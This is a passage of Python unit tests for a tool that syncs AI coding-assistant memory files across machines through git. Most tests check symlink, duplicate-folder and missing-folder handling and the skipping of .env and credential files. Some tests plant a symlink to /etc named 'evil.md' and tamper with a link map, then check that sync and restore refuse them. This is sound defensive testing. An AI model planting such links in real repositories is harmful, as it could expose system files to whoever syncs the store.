    def test_search_and_context_walk_the_store_once(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        for i in range(12):
            (p / ".claude" / f"n{i}.md").parent.mkdir(parents=True, exist_ok=True)
            (p / ".claude" / f"n{i}.md").write_text(f"- note {i}\n")
        sid = s.track(p)
        s.save()
        real = Store.planted_links
        for name, call in (("search", lambda: s.search("note")), ("context", lambda: s.context(p)),
                           ("satellites", s.satellites), ("read", lambda: s.read(sid, ".claude/n0.md"))):
            walks = []
            def counted(self, walks=walks):
                walks.append(1)
                return real(self)
            with unittest.mock.patch.object(Store, "planted_links", counted):
                call()
            self.assertLessEqual(len(walks), 2, name)  # once or twice per command, not once per file

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_link_from_the_remote_is_refused_before_anything_is_merged(self):
        """Rejected at pull time, the store stays exactly as it was, for a rebase and for a join."""
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a-store")
        a.init(machine="a", track_global=False)
        git("remote", "add", "origin", str(remote), cwd=a.root)
        pa = self.project("a/app")
        (pa / "CLAUDE.md").write_text("- from a\n")
        sid = a.track(pa)
        a.sync()
        b = Store(self.tmp / "b-store")  # clones, so a later pull rebases
        b.init(str(remote), machine="b", track_global=False)
        pb = self.project("b/app")
        b.track(pb)
        b.sync()
        c = Store(self.tmp / "c-store")  # started on its own, so its first pull joins
        c.init(machine="c", track_global=False)
        git("remote", "add", "origin", str(remote), cwd=c.root)
        pc = self.project("c/app")
        (pc / "CLAUDE.md").write_text("- from c\n")
        c.track(pc)
        c.save()
        (a.records / sid / "notes").symlink_to(self.tmp / "outside", target_is_directory=True)
        a.git("add", "-A")
        a.git("commit", "-qm", "a planted link")
        a.git("push", "-q", "origin", "HEAD")
        for store in (b, c):
            head = store.git("rev-parse", "HEAD").stdout
            state = (store.root / ".git" / "punk-state.json").read_text()
            with self.assertRaises(NeedsAttention) as e:
                store.sync()
            self.assertIn(f"records/{sid}/notes", str(e.exception))
            self.assertEqual(store.git("rev-parse", "HEAD").stdout, head)
            self.assertEqual((store.root / ".git" / "punk-state.json").read_text(), state)
            self.assertEqual(store.planted_links(), [])
        a.git("rm", "-q", f"records/{sid}/notes")
        a.git("commit", "-qm", "link removed")
        a.git("push", "-q", "origin", "HEAD")
        # a link anywhere in the tree, whatever its case (Records/ is records/ on macOS and Windows),
        # and in a fresh clone too
        blob = subprocess.run(["git", "-C", str(a.root), "hash-object", "-w", "--stdin"], input="/etc",
                              capture_output=True, text=True, check=True).stdout.strip()
        a.git("update-index", "--add", "--cacheinfo", f"120000,{blob},Records/{sid}/evil.md")
        a.git("commit", "-qm", "a link in another case")
        a.git("push", "-q", "origin", "HEAD")
        head = b.git("rev-parse", "HEAD").stdout
        with self.assertRaises(NeedsAttention) as e:
            b.sync()
        self.assertIn(f"Records/{sid}/evil.md", str(e.exception))
        self.assertEqual(b.git("rev-parse", "HEAD").stdout, head)
        d = Store(self.tmp / "d-store")
        with self.assertRaises(NeedsAttention):
            d.init(str(remote), machine="d", track_global=False)
        self.assertFalse(d.root.exists())  # the refused clone is not left behind
        e_store = Store(self.tmp / "e-store")
        e_store.root.mkdir()  # a folder that already exists, empty: emptied again, kept
        with self.assertRaises(NeedsAttention):
            e_store.init(str(remote), machine="e", track_global=False)
        self.assertEqual(list(e_store.root.iterdir()), [])
        a.git("rm", "-q", "--cached", f"Records/{sid}/evil.md")
        a.git("commit", "-qm", "removed")
        a.git("push", "-q", "origin", "HEAD")
        acts = c.sync()  # now the join goes ahead, and a's version of CLAUDE.md is a conflict here
        self.assertIn(("conflict", "CLAUDE.md"), [(x.kind, x.rel) for x in acts])
        self.assertEqual((pc / "CLAUDE.md").read_text(), "- from c\n")

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_session_start_reports_a_planted_link_as_attention(self):
        from punk_records import hooks
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_text("x\n")
        sid = s.track(p)
        s.save()
        (s.records / sid / "notes").symlink_to(self.tmp, target_is_directory=True)
        out = hooks.session(s, "start", p)
        self.assertTrue(out.attention)
        self.assertFalse(out.failed)

    def test_init_clones_an_empty_remote(self):
        """A new empty remote, or a bare repo made on git's default `master`, has no commit to check
        for planted links; init must still work there (regressed once in review of #59)."""
        for name, branch in (("empty", None), ("bare-master", "master")):
            remote = self.tmp / f"{name}.git"
            args = ["init", "-q", "--bare", str(remote)] + (["-b", branch] if branch else [])
            git(*args, cwd=self.tmp)
            s = Store(self.tmp / f"{name}-store")
            s.init(str(remote), machine=name, track_global=False)
            self.assertTrue(s.exists())
            self.assertEqual(s.planted_links(), [])

    def test_dotfiles_in_skill_folders_are_skipped(self):
        """#62: a `.env` or credentials file in a skill, command or agent folder is never synced, and
        is reported as skipped; ordinary skill files and the `.claude/.napkin.md` memory still are."""
        home = Path(os.environ["HOME"])
        p = self.project("app")
        keep_project = [".claude/skills/deploy/SKILL.md", ".claude/skills/deploy/run.mjs",
                        ".claude/agents/reviewer.md", ".claude/.napkin.md"]
        skip_project = [".claude/skills/deploy/.env", ".claude/skills/deploy/.gitignore",
                        ".claude/commands/.private/ship.md", ".claude/agents/.credentials.json"]
        for rel in keep_project + skip_project:
            (p / rel).parent.mkdir(parents=True, exist_ok=True)
            (p / rel).write_text("x\n")
        found = scan(p, "project")
        self.assertEqual(sorted(found.files), sorted(keep_project))
        # .credentials.json under a project's agents/ would not sync anyway (only *.md there), and a
        # .gitignore is skipped quietly: no warning for either
        warned = [r for r in skip_project if r not in (".claude/agents/.credentials.json",
                                                       ".claude/skills/deploy/.gitignore")]
        self.assertEqual(sorted(rel for rel, _ in found.warnings), sorted(warned))
        xc = "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig"
        keep_global = [".claude/skills/pdf/SKILL.md", f"{xc}/skills/pdf/SKILL.md"]
        skip_global = [".claude/skills/pdf/.env", f"{xc}/skills/pdf/.env", ".claude/commands/.secrets.md"]
        for rel in keep_global + skip_global + [".claude/skills/.trash/1/x/SKILL.md"]:
            (home / rel).parent.mkdir(parents=True, exist_ok=True)
            (home / rel).write_text("x\n")
        found = scan(home, "global")
        self.assertEqual(sorted(found.files), sorted(keep_global))
        self.assertEqual(sorted(rel for rel, _ in found.warnings), sorted(skip_global))  # trash: silent
        # what the store's own exclude covers is not reported either
        self.assertEqual(sorted(rel for rel, _ in scan(home, "global", {"exclude": [".claude/skills/pdf/*"]}).warnings),
                         sorted(r for r in skip_global if not r.startswith(".claude/skills/pdf/")))
        # nothing to say about .DS_Store, or about a folder the patterns would not take anyway
        for rel in (".claude/skills/deploy/.DS_Store", "sub/.claude/skills/y/.env"):
            (p / rel).parent.mkdir(parents=True, exist_ok=True)
            (p / rel).write_text("x\n")
        self.assertEqual(sorted(rel for rel, _ in scan(p, "project").warnings), sorted(warned))
        # one already in a store leaves it on the next save
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        sid = s.track(p)
        s.save()
        old = s.records / sid / ".claude" / "skills" / "deploy" / ".env"
        old.parent.mkdir(parents=True, exist_ok=True)
        old.write_text("API=1\n")
        s.git("add", "-A")
        s.git("commit", "-qm", "an older punk saved it")
        acts = s.save()
        self.assertIn(("delete", ".claude/skills/deploy/.env"), [(x.kind, x.rel) for x in acts])
        self.assertIn(("skipped", ".claude/skills/deploy/.env"), [(x.kind, x.rel) for x in acts])
        self.assertFalse(old.exists())
        self.assertTrue((p / ".claude" / "skills" / "deploy" / ".env").is_file())  # local file untouched

    def test_prune_never_deletes_a_file_that_stopped_being_a_memory(self):
        """When a path becomes a never-memory (an exclude, a dotfile in a skill folder), other machines
        stop tracking it; `restore --prune` must not delete their local copy (review of #67)."""
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a-store")
        a.init(machine="a", track_global=False)
        git("remote", "add", "origin", str(remote), cwd=a.root)
        pa = self.project("a/app")
        (pa / ".claude" / "skills" / "s").mkdir(parents=True)
        (pa / ".claude" / "skills" / "s" / "notes.md").write_text("- shared\n")
        a.track(pa)
        a.sync()
        b = Store(self.tmp / "b-store")
        b.init(str(remote), machine="b", track_global=False)
        pb = self.project("b/app")
        b.track(pb)
        b.sync()
        self.assertTrue((pb / ".claude" / "skills" / "s" / "notes.md").is_file())
        (a.root / "punk.json").write_text(json.dumps({"include": [], "exclude": [".claude/skills/s/*"]}))
        a.git("add", "-A")
        a.git("commit", "-qm", "exclude it")
        a.sync()
        b.sync()
        b.restore(prune=True)
        self.assertEqual((pb / ".claude" / "skills" / "s" / "notes.md").read_text(), "- shared\n")
        self.assertEqual([x.kind for x in b.restore(prune=True)], [])  # no longer tracked, nothing to say

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_linked_global_folder_is_synced_once(self):
        """#63: Xcode's agents folder linked to ~/.claude/agents (or the whole ClaudeAgentConfig linked to
        ~/.claude) was walked as well, so every file was stored twice and drifted apart on other
        machines. What a link only duplicates is skipped with one note; a dotfiles-style link that is
        the only way to a folder is still followed."""
        home = Path(os.environ["HOME"])
        xc = home / "Library/Developer/Xcode/CodingAssistant"
        (home / ".claude/agents").mkdir(parents=True)
        (home / ".claude/agents/reviewer.md").write_text("- review\n")
        (home / ".claude/CLAUDE.md").write_text("- mine\n")
        (xc / "ClaudeAgentConfig").mkdir(parents=True)
        (xc / "ClaudeAgentConfig/agents").symlink_to(home / ".claude/agents", target_is_directory=True)
        os.symlink("reviewer.md", home / ".claude/agents/alias.md")  # a file link, recorded once too
        found = scan(home, "global")
        self.assertEqual(sorted(found.files), [".claude/CLAUDE.md", ".claude/agents/reviewer.md"])
        self.assertEqual(sorted(found.links), [".claude/agents/alias.md"])
        os.unlink(home / ".claude/agents/alias.md")
        self.assertEqual([(rel, "synced there" in why) for rel, why in found.warnings],
                         [("Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig/agents", True)])
        # the whole folder linked: its CLAUDE.md and agents are the same files again
        (xc / "ClaudeAgentConfig/agents").unlink()
        (xc / "ClaudeAgentConfig").rmdir()
        (xc / "ClaudeAgentConfig").symlink_to(home / ".claude", target_is_directory=True)
        found = scan(home, "global")
        self.assertEqual(sorted(found.files), [".claude/CLAUDE.md", ".claude/agents/reviewer.md"])
        self.assertEqual([rel for rel, _ in found.warnings],
                         ["Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig"])
        # a symlinked memory under it is recorded once, under ~/.claude
        (home / ".claude/napkin.md").write_text("- napkin\n")
        (home / ".claude/CLAUDE.md").rename(home / ".claude/CLAUDE.real")
        os.symlink("napkin.md", home / ".claude/CLAUDE.md")
        self.assertEqual(sorted(scan(home, "global").links), [".claude/CLAUDE.md"])
        os.unlink(home / ".claude/CLAUDE.md")
        (home / ".claude/napkin.md").unlink()
        (home / ".claude/CLAUDE.real").rename(home / ".claude/CLAUDE.md")
        s = Store(self.tmp / "s")
        s.init()
        acts = s.save()
        self.assertIn(("skipped", "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig"),
                      [(x.kind, x.rel) for x in acts])
        self.assertFalse((s.records / "global" / "Library").exists())
        # spelled differently on a case-insensitive file system: the same folder, found by identity
        if (home / ".CLAUDE").exists():
            (xc / "ClaudeAgentConfig").unlink()
            (xc / "ClaudeAgentConfig").symlink_to(home / ".CLAUDE", target_is_directory=True)
            self.assertEqual(sorted(scan(home, "global").files), [".claude/CLAUDE.md", ".claude/agents/reviewer.md"])
        # dotfiles: ~/.claude is a link into a dotfiles folder, the only way there: still synced
        (xc / "ClaudeAgentConfig").unlink()
        shutil.move(str(home / ".claude"), str(home / "dotfiles-claude"))
        (home / ".claude").symlink_to(home / "dotfiles-claude", target_is_directory=True)
        found = scan(home, "global")
        self.assertEqual(sorted(found.files), [".claude/CLAUDE.md", ".claude/agents/reviewer.md"])
        self.assertEqual(found.warnings, [])
        # a chain: Xcode's folder linked to ~/.claude, itself linked to dotfiles: still stored once
        (xc / "ClaudeAgentConfig").symlink_to(home / ".claude", target_is_directory=True)
        found = scan(home, "global")
        self.assertEqual(sorted(found.files), [".claude/CLAUDE.md", ".claude/agents/reviewer.md"])
        self.assertEqual([rel for rel, _ in found.warnings],
                         ["Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig"])

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_duplicate_link_is_known_before_anything_is_restored(self):
        """#63, review: on a first restore ~/.claude is still empty, yet Xcode's ClaudeAgentConfig linked
        to it must already count as a duplicate, decided from the folders, not from their files."""
        home = Path(os.environ["HOME"])
        xc = home / "Library/Developer/Xcode/CodingAssistant"
        (home / ".claude").mkdir()
        xc.mkdir(parents=True)
        (xc / "ClaudeAgentConfig").symlink_to(home / ".claude", target_is_directory=True)
        found = scan(home, "global")
        self.assertEqual(found.files, [])
        self.assertEqual(sorted(found.duplicate_links), ["Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig"])

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_the_duplicate_is_the_link_that_duplicates(self):
        """#63, review round 3: in a dotfiles ~/.claude whose agents folder links to the real Xcode
        folder, only that agents link is the duplicate, not all of ~/.claude; and a link to a folder
        that does not exist yet is compared by where it points."""
        home = Path(os.environ["HOME"])
        xc = home / "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig"
        (home / "dot/claude/skills/s").mkdir(parents=True)
        (home / "dot/claude/CLAUDE.md").write_text("- mine\n")
        (home / "dot/claude/skills/s/SKILL.md").write_text("# s\n")
        (home / ".claude").symlink_to(home / "dot/claude", target_is_directory=True)
        (xc / "agents").mkdir(parents=True)
        (xc / "agents/a.md").write_text("- a\n")
        (home / "dot/claude/agents").symlink_to(xc / "agents", target_is_directory=True)
        found = scan(home, "global")
        self.assertEqual(sorted(found.duplicate_links), [".claude/agents"])
        self.assertEqual(sorted(found.files), [".claude/CLAUDE.md", ".claude/skills/s/SKILL.md",
                                               "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig/agents/a.md"])
        # links to folders not created yet: compared by the path they point to
        shutil.rmtree(home / "dot")
        os.unlink(home / ".claude")
        shutil.rmtree(xc)
        xc.parent.mkdir(parents=True, exist_ok=True)
        xc.symlink_to(home / ".claude", target_is_directory=True)  # ~/.claude does not exist yet
        self.assertEqual(sorted(scan(home, "global").duplicate_links), [str(xc.relative_to(home))])
        xc.unlink()
        (home / ".claude").mkdir()
        (xc).mkdir()
        (xc / "agents").symlink_to(home / ".claude/agents", target_is_directory=True)  # agents/ not there yet
        self.assertEqual(sorted(scan(home, "global").duplicate_links), [str((xc / "agents").relative_to(home))])

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_odd_links_are_compared_safely(self):
        """#63, review round 4: a symlink loop is never a duplicate and does not stop the scan; the
        folder of a single-file pattern (Xcode's codex/AGENTS.md) is compared; a link to a folder
        not there yet is matched however it is spelled, where the file system ignores case."""
        home = Path(os.environ["HOME"])
        xc = home / "Library/Developer/Xcode/CodingAssistant"
        (home / ".claude").mkdir()
        (home / ".claude/CLAUDE.md").write_text("- mine\n")
        (home / ".claude/agents").symlink_to(home / ".claude/agents2", target_is_directory=True)
        (home / ".claude/agents2").symlink_to(home / ".claude/agents", target_is_directory=True)
        (xc / "ClaudeAgentConfig").mkdir(parents=True)
        (xc / "ClaudeAgentConfig/agents").symlink_to(home / ".claude/agents", target_is_directory=True)
        found = scan(home, "global")
        self.assertEqual((found.files, sorted(found.duplicate_links)), ([".claude/CLAUDE.md"], []))
        for link in (home / ".claude/agents", home / ".claude/agents2", xc / "ClaudeAgentConfig/agents"):
            link.unlink()
        # codex: only the single-file pattern codex/AGENTS.md names Xcode's folder
        (home / ".codex").mkdir()
        (home / ".codex/AGENTS.md").write_text("- codex\n")
        (xc / "codex").symlink_to(home / ".codex", target_is_directory=True)
        found = scan(home, "global")
        self.assertIn(".codex/AGENTS.md", found.files)
        self.assertNotIn("Library/Developer/Xcode/CodingAssistant/codex/AGENTS.md", found.files)
        self.assertEqual(sorted(found.duplicate_links), ["Library/Developer/Xcode/CodingAssistant/codex"])
        probe = home / "CaseProbe"
        probe.mkdir()
        insensitive = (home / "caseprobe").exists()
        probe.rmdir()
        if insensitive:  # ~/.claude has no agents/ yet; Xcode's agents links to ~/.CLAUDE/Agents
            (xc / "ClaudeAgentConfig/agents").symlink_to(home / ".CLAUDE/Agents", target_is_directory=True)
            self.assertIn("Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig/agents",
                          scan(home, "global").duplicate_links)

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_restore_skips_a_linked_folder_it_cannot_write_through(self):
        """A folder on the path that links to a folder not on this machine (a drive not mounted, a loop)
        is reported once as skipped; one linking out of the satellite once as blocked. Restore used to
        stop on either, FileExistsError or "refusing to write outside", before restoring the rest."""
        home = Path(os.environ["HOME"])
        xc = "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig/agents"
        (home / xc).mkdir(parents=True)
        (home / xc / "r.md").write_text("- r\n")
        (home / xc / "s.md").write_text("- s\n")
        (home / ".claude").mkdir()
        (home / ".claude/CLAUDE.md").write_text("- mine\n")
        app = self.project("app")
        (app / ".claude/rules").mkdir(parents=True)
        (app / ".claude/rules/style.md").write_text("- tabs\n")
        os.symlink("style.md", app / ".claude/rules/alias.md")  # symlinked memories under the link,
        (app / "CLAUDE.md").write_text("- app\n")
        os.symlink("../../CLAUDE.md", app / ".claude/rules/root.md")  # one to a file outside it,
        os.symlink(".claude/rules/style.md", app / "AGENTS.md")  # and one from outside into it
        memory = auto_memory_dir(app)
        memory.mkdir(parents=True)
        (memory / "MEMORY.md").write_text("- auto\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        sid = store.track(app)
        store.save()
        store._write_links(sid, {**store._links(sid), ".claude/run.sh": "CLAUDE.md"})  # tampered
        store.commit("tampered")
        outside = self.tmp / "outside"
        outside.mkdir()
        loop = home / "loop"
        loop.symlink_to(home / "loop2", target_is_directory=True)
        (home / "loop2").symlink_to(loop, target_is_directory=True)
        for target in (home / "notes/agents", self.tmp / "gone", outside, loop):
            with self.subTest(target=target.name):
                for folder in (home / xc, app / ".claude", memory):
                    if folder.is_symlink():
                        folder.unlink()
                    shutil.rmtree(folder, ignore_errors=True)
                (home / xc).symlink_to(target, target_is_directory=True)
                (app / ".claude").symlink_to(loop if target == loop else app / "nowhere", target_is_directory=True)
                memory.symlink_to(self.tmp / "unmounted", target_is_directory=True)
                (home / ".claude/CLAUDE.md").unlink(missing_ok=True)  # files after the link come back
                for f in (app / "CLAUDE.md", app / "AGENTS.md"):
                    f.unlink(missing_ok=True)
                state = store.load_state()
                state["synced"], state["links"] = {}, {}  # as on a machine restoring these the first time
                store.save_state(state)
                actions = store.restore(force=True)
                xc_kind = "blocked" if target == outside else "skipped"  # this machine never gets them
                self.assertEqual(sorted((a.kind, a.sat, a.rel) for a in actions),
                                 sorted([(xc_kind, "global", xc), ("skipped", sid, ".claude"),
                                         ("skipped", sid, AUTO_MEMORY), ("add", "global", ".claude/CLAUDE.md"),
                                         ("add", sid, "CLAUDE.md"),
                                         ("blocked", sid, ".claude/run.sh")]))
                self.assertEqual((home / ".claude/CLAUDE.md").read_text(), "- mine\n")
                self.assertFalse((home / "notes").exists() or (self.tmp / "gone").exists()
                                 or (app / "nowhere").exists() or (self.tmp / "unmounted").exists())
                self.assertEqual(list(outside.iterdir()), [])
        state = store.load_state()
        state["synced"], state["links"] = {}, {}
        store.save_state(state)
        (app / ".claude").unlink()
        locked = self.tmp / "locked"
        (locked / "inner").mkdir(parents=True)
        (app / ".claude").symlink_to(locked / "inner", target_is_directory=True)
        locked.chmod(0)  # a folder this user cannot read: exists() raises PermissionError on 3.9
        try:
            kinds = {a.rel: a.kind for a in store.restore(ids=[sid])}
        finally:
            locked.chmod(0o755)
        if os.geteuid() != 0:  # root reads it anyway
            self.assertEqual(kinds[".claude"], "skipped")
        (app / ".claude").unlink()
        (app / ".claude").symlink_to(outside, target_is_directory=True)
        actions = store.restore(ids=[sid])
        self.assertIn(("blocked", ".claude"), [(a.kind, a.rel) for a in actions])
        self.assertEqual(list(outside.iterdir()), [])
        # a folder linked to another folder in HOME is written through as before
        (home / xc).unlink()
        (home / "xcode-agents").mkdir()
        (home / xc).symlink_to(home / "xcode-agents", target_is_directory=True)
        actions = store.restore(ids=["global"])
        self.assertEqual(sorted((a.kind, a.rel) for a in actions), [("add", f"{xc}/r.md"), ("add", f"{xc}/s.md")])
        self.assertEqual(sorted(p.name for p in (home / "xcode-agents").iterdir()), ["r.md", "s.md"])

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_restore_skips_auto_memory_behind_a_claude_folder_not_here(self):
        """Review round 2: ~/.claude, or ~/.claude/projects, linked to dotfiles not on this machine made
        restoring a project's auto memory fail with FileExistsError. A relative link's note names the
        folder it really points to."""
        home = Path(os.environ["HOME"])
        (home / "dotfiles/claude/agents").mkdir(parents=True)
        (home / "dotfiles/claude/agents/a.md").write_text("- a\n")
        (home / ".claude").symlink_to("dotfiles/claude", target_is_directory=True)
        app = self.project("app")
        (app / "CLAUDE.md").write_text("- app\n")
        memory = auto_memory_dir(app)
        memory.mkdir(parents=True)
        (memory / "MEMORY.md").write_text("- auto\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        sid = store.track(app)
        store.save()

        def fresh():
            state = store.load_state()
            state["synced"], state["links"] = {}, {}
            store.save_state(state)
            (app / "CLAUDE.md").unlink(missing_ok=True)
        shutil.rmtree(home / "dotfiles/claude/agents")
        (home / "dotfiles/claude/agents").symlink_to("../shared/agents", target_is_directory=True)
        shutil.rmtree(home / "dotfiles/claude/projects")
        (home / "dotfiles/claude/projects").symlink_to(self.tmp / "gone", target_is_directory=True)
        fresh()
        got = {(a.kind, a.sat, a.rel): a.note for a in store.restore()}
        self.assertEqual(sorted(got), sorted([("skipped", "global", ".claude/agents"),
                                              ("skipped", sid, AUTO_MEMORY), ("add", sid, "CLAUDE.md")]))
        self.assertIn(str(Path(os.path.realpath(home)) / "dotfiles/shared/agents"),
                      got[("skipped", "global", ".claude/agents")])
        (home / ".claude").unlink()
        (home / ".claude").symlink_to("elsewhere/claude", target_is_directory=True)  # not here at all
        fresh()
        got = sorted((a.kind, a.sat, a.rel) for a in store.restore())
        self.assertEqual(got, sorted([("skipped", "global", ".claude"), ("skipped", sid, AUTO_MEMORY),
                                      ("add", sid, "CLAUDE.md")]))
        self.assertFalse((home / "elsewhere").exists() or (self.tmp / "gone").exists())
        # auto memory's project folder itself, and a config folder inside a link to dotfiles not here
        (home / ".claude").unlink()
        (home / "dotfiles/claude/projects").unlink()
        (home / "dotfiles/claude/projects").mkdir()
        (home / ".claude").symlink_to("dotfiles/claude", target_is_directory=True)
        memory.parent.symlink_to(self.tmp / "gone", target_is_directory=True)
        cases = [({}, memory.parent), ({"CLAUDE_CONFIG_DIR": str(home / "dots/claude")}, home / "dots")]
        (home / "dots").symlink_to(self.tmp / "unmounted", target_is_directory=True)
        for env, link in cases:
            with self.subTest(link=link.name), unittest.mock.patch.dict(os.environ, env):
                fresh()
                got = {(a.kind, a.sat, a.rel): a.note for a in store.restore(ids=[sid])}
                self.assertEqual(sorted(got), [("add", sid, "CLAUDE.md"), ("skipped", sid, AUTO_MEMORY)])
                self.assertFalse((self.tmp / "gone").exists() or (self.tmp / "unmounted").exists())

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_save_keeps_files_behind_a_folder_not_here(self):
        """#78: a folder linked to one not on this machine (a drive not mounted, dotfiles not checked
        out, a loop) is not here right now, not deleted: save keeps its files, symlinked memories and
        auto memory in the store, sync lists each folder once, and nothing changes when it is back."""
        home = Path(os.environ["HOME"])
        xc = "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig/agents"
        drive = home / "notes/agents"
        drive.mkdir(parents=True)
        (drive / "r.md").write_text("- r\n")
        (home / xc).parent.mkdir(parents=True)
        (home / xc).symlink_to(drive, target_is_directory=True)
        claude = home / ".claude"
        (claude / "agents").mkdir(parents=True)
        (claude / "CLAUDE.md").write_text("- mine\n")
        (claude / "agents/a.md").write_text("- a\n")
        os.symlink("a.md", claude / "agents/alias.md")
        app = self.project("app")
        (app / "CLAUDE.md").write_text("- app\n")
        memory = auto_memory_dir(app)
        memory.mkdir(parents=True)
        (memory / "MEMORY.md").write_text("- auto\n")
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        store = Store(self.tmp / "store")
        store.init(machine="a")
        store.git("remote", "add", "origin", str(remote))
        sid = store.track(app)
        store.sync()

        def records():
            return sorted(p.relative_to(store.records).as_posix() for p in store.records.rglob("*.md"))
        before, synced = records(), store.load_state()["synced"]
        self.assertEqual(before, sorted([f"global/{xc}/r.md", "global/.claude/CLAUDE.md",
                                         "global/.claude/agents/a.md", f"{sid}/CLAUDE.md",
                                         f"{sid}/{AUTO_MEMORY}/MEMORY.md"]))
        links = store._links("global")
        self.assertEqual(links, {".claude/agents/alias.md": ".claude/agents/a.md"})
        loop = home / "loop"
        loop.symlink_to(home / "loop2", target_is_directory=True)
        (home / "loop2").symlink_to(loop, target_is_directory=True)
        for name in ("missing", "loop"):
            with self.subTest(target=name):
                (self.tmp / "away").mkdir()
                for folder in (drive, claude):  # ~/.claude becomes a link to dotfiles not checked out
                    shutil.move(str(folder), str(self.tmp / "away" / folder.name))
                claude.symlink_to(loop if name == "loop" else home / "dotfiles/claude",
                                  target_is_directory=True)
                if name == "loop":
                    (home / xc).unlink()
                    (home / xc).symlink_to(loop, target_is_directory=True)
                actions = store.sync()
                self.assertEqual(sorted((a.kind, a.sat, a.rel) for a in actions),
                                 sorted([("skipped", "global", ".claude"), ("skipped", "global", xc),
                                         ("skipped", sid, AUTO_MEMORY)]))
                self.assertTrue(all(a.note.endswith("which is not on this machine; left as it is")
                                    for a in actions))
                self.assertEqual(records(), before)
                self.assertEqual(store._links("global"), links)
                self.assertEqual(store.load_state()["synced"], synced)
                # back again: nothing to do
                claude.unlink()
                for folder in (drive, claude):
                    shutil.move(str(self.tmp / "away" / folder.name), str(folder))
                (self.tmp / "away").rmdir()
                if name == "loop":
                    (home / xc).unlink()
                    (home / xc).symlink_to(drive, target_is_directory=True)
                self.assertEqual(store.sync(), [])
        # a folder restore lists that save did not (not synced here yet) is still listed by sync
        shutil.move(str(drive), str(self.tmp / "drive-away"))
        state = store.load_state()
        state["synced"]["global"] = {k: v for k, v in state["synced"]["global"].items() if not k.startswith(xc)}
        store.save_state(state)
        self.assertEqual([(a.kind, a.rel) for a in store.sync()], [("skipped", xc)])
        shutil.move(str(self.tmp / "drive-away"), str(drive))
        store.sync()
        # really deleted, with the folder here: still a deletion
        (drive / "r.md").unlink()
        os.unlink(claude / "agents/alias.md")
        self.assertEqual(sorted((a.kind, a.rel, a.note) for a in store.save()),
                         [("delete", ".claude/agents/alias.md", "symlink"), ("delete", f"{xc}/r.md", "")])
        # ~/.claude linked out of HOME is still read by save, so a file deleted there is still deleted
        shutil.move(str(claude), str(self.tmp / "outside-claude"))
        claude.symlink_to(self.tmp / "outside-claude", target_is_directory=True)
        store.save()
        (self.tmp / "outside-claude/agents/a.md").unlink()
        self.assertIn(("delete", ".claude/agents/a.md"), [(a.kind, a.rel) for a in store.save()])
        # and in a real folder below a walk root there, which scan walks: not held as unwalked (#94)
        (self.tmp / "outside-claude/agents/team").mkdir()
        (self.tmp / "outside-claude/agents/team/b.md").write_text("- b\n")
        self.assertIn(("add", ".claude/agents/team/b.md"), [(a.kind, a.rel) for a in store.save()])
        (self.tmp / "outside-claude/agents/team/b.md").unlink()
        self.assertEqual([(a.kind, a.rel) for a in store.save()], [("delete", ".claude/agents/team/b.md")])
        # but a drive not mounted below it holds back as anywhere else (review round 1)
        (self.tmp / "drive2/agents").mkdir(parents=True)
        (self.tmp / "drive2/agents/d.md").write_text("- d\n")
        os.symlink(self.tmp / "drive2/agents", self.tmp / "outside-claude/skills")
        store.save()
        self.assertIn("global/.claude/skills/d.md", records())
        shutil.move(str(self.tmp / "drive2"), str(self.tmp / "drive2-away"))
        self.assertEqual([(a.kind, a.rel) for a in store.save()], [("skipped", ".claude/skills")])
        self.assertIn("global/.claude/skills/d.md", records())

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_save_keeps_files_behind_a_folder_linked_out_of_the_satellite(self):
        """#94: scan never walks into a linked folder below where it starts, so save took the store's
        files behind one that leaves the satellite as deleted, and `restore --prune` deleted them on
        other machines, while restore listed the same folder as blocked. Now save keeps them and lists
        the folder as restore does, once in sync; nothing is read from or written to where it points."""
        home = Path(os.environ["HOME"])
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        app = self.project("app")
        (app / ".claude/rules").mkdir(parents=True)
        (app / ".claude/rules/style.md").write_text("- style\n")
        os.symlink("rules/style.md", app / ".claude/alias.md")
        (app / "CLAUDE.md").write_text("- app\n")
        memory = auto_memory_dir(app)
        (memory / "topics").mkdir(parents=True)
        (memory / "topics/t.md").write_text("- topic\n")
        skill = home / ".claude/skills/review"
        skill.mkdir(parents=True)
        (skill / "SKILL.md").write_text("- review\n")
        a = Store(self.tmp / "a")
        a.init(machine="a")
        a.git("remote", "add", "origin", str(remote))
        sid = a.track(app)
        a.sync()
        b = Store(self.tmp / "b")
        b.init(remote=str(remote), machine="b", track_global=False)
        app_b = self.project("app_b")
        b.track(app_b)
        b.sync()

        def records():
